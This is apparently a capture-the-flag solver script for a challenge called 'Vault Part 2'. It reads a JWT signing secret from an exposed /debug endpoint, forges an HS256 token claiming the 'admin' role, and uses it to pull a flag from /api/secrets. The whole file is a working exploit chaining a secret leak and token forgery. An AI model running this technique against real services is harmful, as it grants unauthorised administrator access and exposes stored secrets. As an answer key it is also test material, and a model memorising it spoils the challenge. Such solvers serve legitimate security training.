#!/usr/bin/env python3
"""Vault Part 2: sign an HS256 JWT with role "admin" using the key leaked by /debug in part 1."""
import base64
import hashlib
import hmac
import json
import re
import sys
import urllib.request

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:31006").rstrip("/")
secret = json.load(urllib.request.urlopen(base + "/debug", timeout=10))["env"]["VAULT_JWT_SECRET"]


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


head = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
body = b64url(json.dumps({"sub": "centrum-solver", "role": "admin"}).encode())
sig = b64url(hmac.new(secret.encode(), f"{head}.{body}".encode(), hashlib.sha256).digest())
req = urllib.request.Request(base + "/api/secrets", headers={"Authorization": f"Bearer {head}.{body}.{sig}"})
resp = urllib.request.urlopen(req, timeout=10).read().decode()
m = re.search(r"centrum\{[^}]+\}", resp)
if not m:
    sys.exit(f"flag not found: {resp}")
print(m.group(0))
